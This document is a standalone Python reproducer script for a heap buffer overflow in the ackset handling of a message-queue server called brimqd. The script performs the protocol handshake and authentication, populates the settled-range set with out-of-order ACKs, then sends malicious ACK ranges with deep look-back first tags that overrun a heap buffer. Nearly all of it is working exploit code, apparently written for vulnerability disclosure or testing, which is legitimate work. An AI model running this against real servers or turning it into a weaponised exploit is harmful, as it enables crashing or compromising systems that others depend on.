#!/usr/bin/env python3
"""Reproducer for the brimqd ackset heap overflow (F1).

Drives a consumer link with a wide window, populates the settled-range set
(ackset) with out-of-order single-tag ACKs, then sends ACK ranges whose first
tag is a deep look-back far below the floor. On the original source the
unclamped sub-floor first tag corrupts the ackset's ordered index set and
overruns its buffer; AddressSanitizer reports a heap buffer overflow.

Standard library only. Exit status is ignored.
"""
import argparse
import os
import socket
import struct
import sys
import time

FT_HELLO, FT_AUTH, FT_OPEN, FT_PUT, FT_DELIVER, FT_ACK, FT_PING = 1, 2, 3, 4, 5, 6, 0x0b
ROLE_PRODUCER, ROLE_CONSUMER = 1, 2
LOOKBACK_LIMIT = 2147482623  # 0x80000000 - 1024 - 1


def frame(ftype, link=0, payload=b"", flags=0):
    return struct.pack(">IBBH", len(payload), ftype, flags, link) + payload


def main():
    ap = argparse.ArgumentParser()
    ap.add_argument("--host", default=None)
    ap.add_argument("--port", type=int, default=None)
    args = ap.parse_args()

    host = args.host or os.environ.get("BRIMQ_HOST", "127.0.0.1")
    port = args.port or int(os.environ.get("BRIMQ_PORT", "7676"))
    token = os.environ.get("BRIMQ_TOKEN", "demo-token").encode()
    queue = os.environ.get("BRIMQ_QUEUE", "work").encode()

    deadline = time.time() + 55.0
    s = socket.create_connection((host, port), timeout=5.0)
    s.settimeout(2.0)

    def send(*a, **k):
        s.sendall(frame(*a, **k))

    def drain(limit=0.3):
        s.settimeout(limit)
        data = b""
        try:
            while True:
                chunk = s.recv(65536)
                if not chunk:
                    break
                data += chunk
        except socket.timeout:
            pass
        s.settimeout(2.0)
        return data

    # Handshake.
    send(FT_HELLO, 0, struct.pack(">HII", 3, 1 << 20, 1024))
    drain(0.5)
    send(FT_AUTH, 0, struct.pack(">H", len(token)) + token)
    drain(0.5)

    window = 1024
    # Consumer link 1, producer link 2, both on the target queue.
    send(FT_OPEN, 1, struct.pack(">H", len(queue)) + queue +
         struct.pack(">BIIII", ROLE_CONSUMER, window, 600000, 600000, 0))
    drain(0.3)
    send(FT_OPEN, 2, struct.pack(">H", len(queue)) + queue +
         struct.pack(">BIIII", ROLE_PRODUCER, window, 600000, 600000, 0))
    drain(0.3)

    # Publish our own messages.
    npub = 300
    for i in range(npub):
        send(FT_PUT, 2, struct.pack(">III", i + 1, 0, 1) + b"x")
    time.sleep(0.2)

    # Collect delivered tags.
    data = b""
    for _ in range(40):
        if time.time() > deadline:
            break
        chunk = drain(0.3)
        if not chunk:
            if data:
                break
            continue
        data += chunk
    tags = []
    off = 0
    while off + 8 <= len(data):
        ln, ft, fl, lk = struct.unpack(">IBBH", data[off:off + 8])
        body = data[off + 8:off + 8 + ln]
        if ft == FT_DELIVER and len(body) >= 4:
            tags.append(struct.unpack(">I", body[:4])[0])
        off += 8 + ln

    if len(tags) < 12:
        # Not enough delivered; still attempt with what we have.
        tags = tags or [1]

    floor = tags[0]

    # Populate the ackset with out-of-order single-tag runs so it holds several
    # disjoint ranges above the floor.
    for i in range(2, len(tags), 2):
        send(FT_ACK, 1, struct.pack(">BII", 1, tags[i], tags[i]))
    drain(0.3)

    # Malicious settles: first tag is a deep look-back below the floor (within
    # the documented limit) while last is a delivered, above-floor tag. This
    # drives the unclamped first into ackset_add on the original source.
    last = tags[min(5, len(tags) - 1)]
    for dist in (LOOKBACK_LIMIT, LOOKBACK_LIMIT - 1, 0x40000000,
                 0x7ffffff0, 1000000, 100000):
        if time.time() > deadline:
            break
        first = (floor - dist) & 0xffffffff
        # several ranges in one frame to stress the index arithmetic
        payload = struct.pack(">B", 3)
        payload += struct.pack(">II", first, last)
        payload += struct.pack(">II", (floor - (dist // 2)) & 0xffffffff, last)
        payload += struct.pack(">II", (floor - (dist // 3)) & 0xffffffff, last)
        try:
            send(FT_ACK, 1, payload)
            drain(0.2)
        except OSError:
            break

    try:
        s.close()
    except OSError:
        pass


if __name__ == "__main__":
    try:
        main()
    except Exception as exc:  # noqa: BLE001
        sys.stderr.write("reproduce.py: %s\n" % exc)
